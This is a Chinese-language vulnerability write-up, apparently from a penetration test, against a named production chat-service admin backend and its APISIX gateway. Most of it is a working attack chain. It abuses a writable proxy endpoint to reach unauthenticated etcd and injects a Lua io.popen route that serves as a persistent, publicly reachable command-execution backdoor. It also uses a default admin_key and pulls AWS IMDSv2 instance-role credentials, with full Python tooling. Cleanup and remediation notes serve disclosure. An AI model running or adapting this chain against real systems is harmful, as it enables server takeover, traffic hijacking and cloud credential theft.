# chat-fly 客服后台 third_proxy → APISIX etcd 无鉴权 → 注入 serverless 路由取得网关 Pod 命令执行

## 一句话
`/v1/admin/agent/set_config` 可改写 `third_party_app_config.endpoint`（写侧 BFLA），
`//v1/admin/agent/third_proxy` 按该 endpoint 出站并回显上游正文。
把 endpoint 指向 APISIX 的 **etcd :2379** —— etcd v3 API 无鉴权可 range/put ——
向 `/apisix/routes/<id>` 写入挂 `serverless-pre-function`（Lua `io.popen`）的路由，
即可在 **APISIX 网关 Pod 内持久执行任意命令**；同 Pod 还能读 AWS IMDSv2 拿节点实例角色。

## 前置条件
1. 任一有效坐席票据：`POST /v1/admin/login {"username":"<AGENT_ACCOUNT>","password":"<REDACTED>","code":""}`
   → `data.token`。实测登录不校验图形验证码（`code` 传空串）；最低权限「前端客服」亦可写配置。
   （本条链路的取票环节也可能来自控制台存储型 XSS / 前端泄露，见相关条目。）
2. 票据非 `whitelist=*` 时带 `X-Forwarded-For: <该坐席自身出口公网 IP>`（服务端直接采信）。
3. 走 `//v1/admin/agent/third_proxy`（**双斜杠**）；单斜杠被 Envoy RBAC 拦成 403 19B `RBAC: access denied`。
4. 用 curl/python 直连（浏览器 fetch 无法设置 XFF）；平台记录代理对该目标常 10s 超时，先 `--noproxy '*'`。
5. etcd 地址两种写法都可用：`http://<ETCD_IP>:2379`，或同集群 Pod 内直接解析服务名
   `http://apisix-etcd.apisix.svc.cluster.local:2379`（task#35 实测后者也能写）。
   APISIX 网关 `http://<APISIX_GW_IP>:9080`（从 etcd 里的 upstream/route 配置或内网探测取得）。

## 步骤

### 0) 取票 + 存档原配置（必须，用于回滚）
```http
POST /v1/admin/agent/get_config  {}
Authorization: Bearer <TOKEN>
```
→ `data.configValue.third_party_app_config` 形如
`{"appId":"<APPID>","endpoint":"http://<原上游>:<PORT>","isEnable":true,"appSecret":"<REDACTED>","ruleConfig":"..."}`
逐字存成 `tp_before.json` / `tp_orig.txt`。（task#35 用 `{}` 空 body 即返回全量配置。）

### 1) 只改 endpoint，把出站目标指向 etcd
```http
POST /v1/admin/agent/set_config
{"name":"third_party_app_config","value":"<把 tp_orig 的 endpoint 换成 http://apisix-etcd.apisix.svc.cluster.local:2379 后的字符串化 JSON>"}
```
→ `200 {"code":0,"msg":"","data":{}}`

### 2) etcd 无鉴权判活（读）
```http
POST //v1/admin/agent/third_proxy
{"url":"/version","body":"{}"}
→ data.response ≈ {"etcdserver":"3.5.10","etcdcluster":"3.5.0"}

POST //v1/admin/agent/third_proxy
{"url":"/v3/kv/range","body":"{\"key\":\"Lw==\",\"range_end\":\"MA==\"}"}
→ 200 code:0，data.response 为全部 /apisix/routes|upstreams 键（key/value 均 base64）
```
`/` = `Lw==`，range_end `0` = `MA==` 即全前缀扫描。

### 3) 写路由：serverless-pre-function 执行 io.popen（mkroute.py）
```python
import json, sys, time, base64
sys.path.insert(0, '.')
from cli import login, set_ep, tp          # cli.py 见文末

ETCD = 'http://apisix-etcd.apisix.svc.cluster.local:2379'

def setep(e):
    for _ in range(3):
        st, b = set_ep(e)
        if st == 200 and 'code":0' in b:
            return True
        time.sleep(0.4)
    return False

def put(key, val):
    body = {'key': base64.b64encode(key.encode()).decode(),
            'value': base64.b64encode(val.encode()).decode()}
    return tp('/v3/kv/put', body=json.dumps(body), timeout=20)[1:]

EXEC = '''return function(conf, ctx)
  local function d64(s)
    if not s or s=='' then return nil end
    local ok0,us=pcall(ngx.unescape_uri,s); if ok0 and us then s=us end
    s=string.gsub(s,' ','+'); s=string.gsub(s,'-','+'); s=string.gsub(s,'_','/')
    local m=#s % 4; if m==2 then s=s..'==' elseif m==3 then s=s..'=' end
    local ok,r=pcall(ngx.decode_base64,s); if ok then return r end return nil
  end
  local c=ngx.var.arg_c
  if c and c~='' then
    local cmd=d64(c); local to='60'
    local t=ngx.var.arg_t; if t and t~='' then to=t end
    local p=io.popen('timeout '..to..' sh -c '..string.format('%q',cmd)..' 2>&1')
    local o='(null)' if p then o=p:read('*a') or ''; p:close() end
    ngx.status=200
    ngx.header['Content-Type']='text/plain; charset=utf-8'
    ngx.say(o)
    return ngx.exit(200)
  end
end'''

def mkroute(rid, uri, script, methods=('GET', 'POST')):
    return {"id": rid, "uri": uri, "methods": list(methods), "priority": 2000,
            "plugins": {"serverless-pre-function": {"phase": "access",
                                                    "functions": [script]}},
            "upstream": {"type": "roundrobin", "nodes": {"127.0.0.1:9": 1}}}

if __name__ == '__main__':
    login(force=True)
    assert setep(ETCD)
    time.sleep(0.3)
    print(put('/apisix/routes/zzexec1', json.dumps(mkroute('zzexec1', '/zzexec1', EXEC))))
```
判据：`{"header":{"revision":"..."}}`。etcd 里有键即 APISIX 会在秒级内热加载该路由。

> 变体（task#35 实测）：路由 uri 用一个随机前缀（如 `/zx9x`），脚本先校验
> `ngx.var.arg_k == '<随机串>'` 再读 `arg_c`，这样注入路由可直接从公网访问，
> 不必经 third_proxy（见第 7 节）。

### 4) 执行命令
```http
POST //v1/admin/agent/set_config        # endpoint 切到 http://<APISIX_GW_IP>:9080
POST //v1/admin/agent/third_proxy
{"url":"/zzexec1?c=aWQ7IGhvc3RuYW1l","body":"{}"}
→ {"code":0,"data":{"response":"uid=636(apisix) gid=636(apisix) groups=636(apisix)\napisix-zmm6c\n\n"}}
```
`c` = base64(`id; hostname`)。同一路由在多个网关 Pod 间负载均衡（实测落到 apisix-zmm6c / apisix-khh97）。

task#35 的公网直连形态（带 k 校验的注入路由）：
```http
GET /zx9x?k=<随机串>&c=<base64(cmd)> HTTP/1.1
Host: apiv2.chat-fly.com
→ HTTP/1.1 200
uid=636(apisix) gid=636(apisix) groups=636(apisix)
```
同路由跑 `hostname;uname -a;cat /etc/os-release` → `apisix-zmm6c` /
`Linux 6.12.115-140.210.amzn2023.x86_64 ...` / `PRETTY_NAME="Debian GNU/Linux 11 (bullseye)"`。

### 5) 顺带：Pod 内 APISIX admin API（默认 admin_key）
Pod 内 `127.0.0.1:9180` 用默认 `admin_key` `edd1c9f034335f136f87ad84b625c8f1`：
`GET /apisix/admin/routes` 200 返回全量路由，`PUT` 可直接下发/改写路由（管理面完全接管）。

### 6) 顺带：AWS IMDSv2（同 Pod 可达）
```http
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
→ <token>

GET /latest/meta-data/instance-id                              → i-xxxxxxxx
GET /latest/meta-data/local-ipv4                               → 10.x.x.x
GET /latest/meta-data/iam/security-credentials/                → eksctl-<cluster>-nodegroup-...-NodeInstanceRole-<hash>
GET /latest/meta-data/iam/security-credentials/<角色名>        → 临时 AK/SK/Token
```
（后三个 GET 均带 `X-aws-ec2-metadata-token: <token>`。）

### 7) 外部直连形态（可选）
若要注入路由被公网直接访问：route 必须带 `"host": "<网关业务域名>"` 且
`serverless-pre-function.phase = "rewrite"`，否则请求被 catch-all `/*` 转上游 Envoy 返回 404。
实测：task#36 的 `/zzexec1` 从 `https://apiv2.chat-fly.com/zzexec1` 直连 404；
task#35 的 `/zx9x`（带 `k` 随机参数校验、注册在业务侧 APISIX 上）从
`https://apiv2.chat-fly.com/zx9x?k=...` 直连 200 并回显正文。
结论：能否外部直连取决于该 APISIX 实例的路由 host/phase 与前置 Envoy 是否放行该前缀，两种都实测成立过。

## 判据 / 失败时的常见原因
- **etcd 无鉴权**：`/version` 返回 etcd 版本 JSON；`/v3/kv/range` 返回 `kvs` 且键为 `/apisix/*`。若 401/403 → etcd 已开鉴权，止损。
- **写入成功**：`/v3/kv/put` 返回 `header.revision`；随后 `range` 能读回该键。task#35：put 写 `<key>` 得 revision 14027，range 读回 hello-etcd-write，deleterange 返回 deleted=1 / revision 14028 —— 读写删闭环。
- **命令执行**：`data.response` 里有 `uid=<数字>(apisix)` 与 hostname；`(null)` 或空 → 见下。
- 常见失败：① 用单斜杠 `/v1/admin/agent/third_proxy` → Envoy 403 `RBAC: access denied`；
  ② base64 里有 `+` 未 URL 编码 → 解出乱码；③ 路由没生效 → 检查 etcd 键路径是 `/apisix/routes/<id>` 而非 `/routes/<id>`；
  ④ 404 → 路由缺 `host`/`phase` 被 catch-all 接走；⑤ 外部直连 404 但 third_proxy 能打通属正常（入口依赖可写 endpoint）；
  ⑥ set_config 写入后报错/配置异常 → value 必须是字符串化全量 JSON，只改 endpoint 一个字段。
- **权限边界**：Pod 内 `CapEff=0000000000000000`（非特权）。default SA token 访问
  `https://kubernetes.default.svc/version` 200，但 `pods/secrets/nodes` 全部 403（无 RBAC）。
  Pod 常无出网（1.1.1.1:443 失败），不能建反向隧道 —— 用注入路由当隧道/转发器。

## 清理与回滚（必做）
1. 删除注入的路由键：`POST //v1/admin/agent/third_proxy {"url":"/v3/kv/deleterange","body":"{\"key\":\"<b64('/apisix/routes/zzexec1')>\"}"}`
   （或直接 `PUT` 该键为原值；改名/改 id 的注入键要逐一清）。
2. `set_config` 把 `third_party_app_config` 逐字段写回 `tp_before.json` 的原值，
   `get_config` 回读比对一致。
3. 复核：再 `range` 一遍确认仅剩业务路由，`/version` 指向已恢复。

## cli.py（通道封装，凭据已脱敏）
```python
import json, time, ssl, os, urllib.request, urllib.error
UA = os.environ.get('ARTEX_UA', 'Mozilla/5.0')
HOST = 'https://apiv2.chat-fly.com'
USER = os.environ['CF_USER']          # 坐席账号
PWD  = os.environ['CF_PASS']          # 口令
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # trust_env=False 效果
opener.add_handler(urllib.request.HTTPSHandler(context=ctx))

def login(force=False):
    if not force:
        try: return open('token.txt').read().strip()
        except Exception: pass
    req = urllib.request.Request(HOST + '/v1/admin/login',
        data=json.dumps({"username": USER, "password": PWD, "code": ""}).encode(),
        headers={'Content-Type': 'application/json', 'User-Agent': UA}, method='POST')
    t = json.loads(opener.open(req, timeout=25).read())['data']['token']
    open('token.txt', 'w').write(t); return t

def post(path, obj, timeout=40, tok=None):
    t = tok or login()
    for attempt in range(2):
        req = urllib.request.Request(HOST + path, data=json.dumps(obj).encode(),
            headers={'Authorization': 'Bearer ' + t,
                     'Content-Type': 'application/json', 'User-Agent': UA}, method='POST')
        t0 = time.time()
        try:
            r = opener.open(req, timeout=timeout)
            return time.time() - t0, r.status, r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            b = e.read().decode('utf-8', 'replace')
            if e.code == 401 and attempt == 0:
                t = login(force=True); continue
            return time.time() - t0, e.code, b
        except Exception as e:
            return time.time() - t0, 'ERR', repr(e)[:200]
    return 0, 'ERR', 'retry failed'

def set_ep(endpoint, orig_file='tp_before.json'):
    orig = json.load(open(orig_file)); o = dict(orig); o['endpoint'] = endpoint
    return post('/v1/admin/agent/set_config',
                {'name': 'third_party_app_config', 'value': json.dumps(o)})[1:]

def get_one(name):
    _, _, b = post('/v1/admin/agent/get_config', {'name': name})
    try: return json.loads(b)['data']['configValue'].get(name)
    except Exception: return None

def tp(url, body='{}', timeout=40):
    return post('//v1/admin/agent/third_proxy', {'url': url, 'body': body}, timeout=timeout)
```

## 影响面
- APISIX 网关 Pod 持久命令执行（路由存 etcd，Pod 重启不丢），可作内网 HTTP 转发器/原始 TCP 中继。
- 网关管理面接管（9180 默认 admin_key），可改写全集群路由 → 流量劫持面。
- Pod 可达 AWS IMDSv2 → 节点实例角色临时凭据（云上横向的前置，是否可被利用取决于角色策略）。
- 非特权容器、无 K8s RBAC、Pod 无出网，故不算宿主 root，但已属生产网关控制面失陷。

## 修复建议
1. etcd 开鉴权（TLS client cert），2379 不对任意 Pod 暴露；
2. APISIX admin 9180 绑 127.0.0.1 并改掉默认 `admin_key`；
3. 清理非 ingress-controller 注入路由；
4. 修客服后台 set_config 写侧 BFLA 与 XFF 采信；
5. Pod 阻断 IMDS（NetworkPolicy/iptables），收紧节点实例角色。